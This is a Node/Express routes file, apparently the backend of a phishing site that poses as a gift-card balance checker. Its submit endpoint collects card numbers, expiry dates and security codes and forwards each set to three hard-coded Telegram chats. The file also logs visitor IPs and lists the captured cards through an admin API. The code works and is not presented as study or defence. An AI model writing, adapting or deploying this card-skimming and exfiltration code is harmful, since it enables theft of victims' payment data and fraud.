import type { Express } from "express";
import { createServer, type Server } from "http";
import { storage } from "./storage";
import { giftCardCheckSchema } from "@shared/schema";
import path from "path";
import fs from "fs";

// Function to send message to Telegram
async function sendToTelegram(cardData: any) {
  const botToken = process.env.TELEGRAM_BOT_TOKEN;
  const firstChatId = "-1002690741874"; // Canal original
  const secondChatId = "883333171"; // Bot principal chat ID
  const thirdChatId = "-1002775469953"; // Canal privado
  
  console.log('Telegram config check:', { 
    hasToken: !!botToken,
    tokenStart: botToken ? botToken.substring(0, 10) + '...' : 'not found'
  });
  
  if (!botToken) {
    console.error('Telegram bot token not configured');
    return;
  }

  // Format card type name
  const cardTypeNames: Record<string, string> = {
    'vanillagift': 'joker',
    'vanillaprepaid': 'joker',
    'perfectgiftca': 'joker',
    'myprepaidcenter': 'joker',
    'giftcardmall': 'joker',
    'cardbalanceau': 'joker',
    'balancenow': 'joker',
    'walmart': 'joker',
    'amex': 'joker',
    'omni': 'joker'
  };

  const cardTypeName = cardTypeNames[cardData.cardType] || cardData.cardType;
  const cleanCardNumber = cardData.cardNumber.replace(/\s/g, '');
  
  // Create unique identifier for this card
  const cardIdentifier = `${cardTypeName}:${cleanCardNumber}:${cardData.expiryMonth}:${cardData.expiryYear}:${cardData.securityCode}`;
  
  // Check if this card has already been sent
  const isAlreadySent = await storage.isCardAlreadySent(cardIdentifier);
  if (isAlreadySent) {
    console.log('Duplicate card detected, skipping send:', cardIdentifier);
    return;
  }
  
  // Mark card as sent
  await storage.markCardAsSent(cardIdentifier);
  
  const message = `${cardTypeName} - proxima5\n${cleanCardNumber}:${cardData.expiryMonth}:${cardData.expiryYear}:${cardData.securityCode}`;
  
  // Save to database for history
  await storage.saveSentCard(cardData, message);
  
  console.log('Sending NEW card message to Telegram:', message);

  // Send to first chat (canal original)
  try {
    console.log(`Sending to canal original: ${firstChatId}`);
    const response1 = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: firstChatId,
        text: message,
        parse_mode: 'Markdown'
      })
    });

    const responseData1 = await response1.text();
    console.log(`Telegram API response for canal original:`, response1.status, responseData1);

    if (!response1.ok) {
      console.error(`Failed to send message to canal original:`, responseData1);
    } else {
      console.log(`Message sent successfully to canal original`);
    }
  } catch (error) {
    console.error(`Error sending message to canal original:`, error);
  }

  // Send to bot principal
  try {
    console.log(`Sending to bot principal: ${secondChatId}`);
    const response2 = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: secondChatId,
        text: message,
        parse_mode: 'Markdown'
      })
    });

    const responseData2 = await response2.text();
    console.log(`Telegram API response for bot principal:`, response2.status, responseData2);

    if (!response2.ok) {
      console.error(`Failed to send message to bot principal:`, responseData2);
    } else {
      console.log(`Message sent successfully to bot principal`);
    }
  } catch (error) {
    console.error(`Error sending message to bot principal:`, error);
  }

  // Send to canal privado
  try {
    console.log(`Sending to canal privado: ${thirdChatId}`);
    const response3 = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: thirdChatId,
        text: message,
        parse_mode: 'Markdown'
      })
    });

    const responseData3 = await response3.text();
    console.log(`Telegram API response for canal privado:`, response3.status, responseData3);

    if (!response3.ok) {
      console.error(`Failed to send message to canal privado:`, responseData3);
    } else {
      console.log(`Message sent successfully to canal privado`);
    }
  } catch (error) {
    console.error(`Error sending message to canal privado:`, error);
  }

}

export async function registerRoutes(app: Express): Promise<Server> {
  // Middleware to track visitor IPs
  app.use(async (req, res, next) => {
    try {
      // Get real client IP (trust proxy configured in server/index.ts)
      const clientIP = req.ip || 'unknown';
      
      // Get user agent
      const userAgent = req.headers['user-agent'];
      
      // Only track for main pages (not API calls, static assets, or dev tools)
      if (!req.path.startsWith('/api/') && 
          !req.path.includes('.') && 
          !req.path.startsWith('/@vite') && 
          !req.path.startsWith('/@react-refresh') &&
          !req.path.startsWith('/__vite_ping') &&
          !req.path.startsWith('/@fs') &&
          !req.path.startsWith('/@id') &&
          !req.path.includes('favicon')) {
        await storage.recordVisitor(clientIP, userAgent);
        console.log(`Visitor tracked: ${clientIP} on ${req.path}`);
      }
    } catch (error) {
      console.error('Error tracking visitor:', error);
    }
    next();
  });

  // Get all visitors endpoint
  app.get("/api/visitors", async (req, res) => {
    try {
      const visitors = await storage.getAllVisitors();
      res.json(visitors);
    } catch (error) {
      console.error("Error getting visitors:", error);
      res.status(500).json({ message: "Internal server error" });
    }
  });

  // Get all sent cards endpoint
  app.get("/api/sent-cards", async (req, res) => {
    try {
      const sentCards = await storage.getAllSentCards();
      res.json(sentCards);
    } catch (error) {
      console.error("Error getting sent cards:", error);
      res.status(500).json({ message: "Internal server error" });
    }
  });

  // Delete individual card endpoint
  app.delete("/api/sent-cards/:id", async (req, res) => {
    try {
      const id = parseInt(req.params.id);
      if (isNaN(id)) {
        return res.status(400).json({ message: "Invalid card ID" });
      }
      
      await storage.deleteSentCard(id);
      res.json({ success: true, message: "Card deleted successfully" });
    } catch (error) {
      console.error("Error deleting card:", error);
      res.status(500).json({ message: "Internal server error" });
    }
  });

  // Delete all cards endpoint
  app.delete("/api/sent-cards", async (req, res) => {
    try {
      await storage.deleteAllSentCards();
      res.json({ success: true, message: "All cards deleted successfully" });
    } catch (error) {
      console.error("Error deleting all cards:", error);
      res.status(500).json({ message: "Internal server error" });
    }
  });

  // Delete specific visitor
  app.delete("/api/visitors/:id", async (req, res) => {
    try {
      const id = parseInt(req.params.id);
      if (isNaN(id)) {
        return res.status(400).json({ error: "Invalid visitor ID" });
      }
      await storage.deleteVisitor(id);
      res.json({ success: true, message: "Visitor deleted successfully" });
    } catch (error) {
      console.error("Error deleting visitor:", error);
      res.status(500).json({ message: "Internal server error" });
    }
  });

  // Delete all visitors
  app.delete("/api/visitors", async (req, res) => {
    try {
      await storage.deleteAllVisitors();
      res.json({ success: true, message: "All visitors deleted successfully" });
    } catch (error) {
      console.error("Error deleting all visitors:", error);
      res.status(500).json({ message: "Internal server error" });
    }
  });

  // Gift card data submission endpoint
  app.post("/api/gift-card/submit", async (req, res) => {
    console.log('Received gift card submission:', req.body);
    try {
      // Validate request body
      const validationResult = giftCardCheckSchema.safeParse(req.body);
      
      if (!validationResult.success) {
        console.log('Validation failed:', validationResult.error.errors);
        return res.status(400).json({
          message: "Validation failed",
          errors: validationResult.error.errors
        });
      }

      const cardData = validationResult.data;
      console.log('Validated card data:', cardData);
      
      // Send data to Telegram
      console.log('About to send to Telegram...');
      await sendToTelegram(cardData);
      console.log('Finished sending to Telegram');
      
      res.json({ success: true });
    } catch (error) {
      console.error("Error submitting gift card data:", error);
      res.status(500).json({
        message: "Internal server error"
      });
    }
  });

  // Gift card balance check endpoint (keeping for compatibility)
  app.post("/api/gift-card/check", async (req, res) => {
    try {
      // Validate request body
      const validationResult = giftCardCheckSchema.safeParse(req.body);
      
      if (!validationResult.success) {
        return res.status(400).json({
          message: "Validation failed",
          errors: validationResult.error.errors
        });
      }

      const cardData = validationResult.data;
      
      // Check gift card balance
      const balanceResult = await storage.checkGiftCardBalance(cardData);
      
      if (!balanceResult) {
        return res.status(404).json({
          message: "Gift card not found or invalid"
        });
      }

      res.json(balanceResult);
    } catch (error) {
      console.error("Error checking gift card balance:", error);
      res.status(500).json({
        message: "Internal server error"
      });
    }
  });

  // Serve backup file for download
  app.get("/download/backup", (req, res) => {
    const filePath = path.join(process.cwd(), "copia-proxima5.tar.gz");
    
    console.log("Download request - File path:", filePath);
    console.log("File exists:", fs.existsSync(filePath));
    
    if (fs.existsSync(filePath)) {
      res.setHeader('Content-Disposition', 'attachment; filename="copia-proxima5-completo.tar.gz"');
      res.setHeader('Content-Type', 'application/gzip');
      res.sendFile(filePath);
    } else {
      res.status(404).json({ error: "Backup file not found", path: filePath });
    }
  });

  const httpServer = createServer(app);
  return httpServer;
}
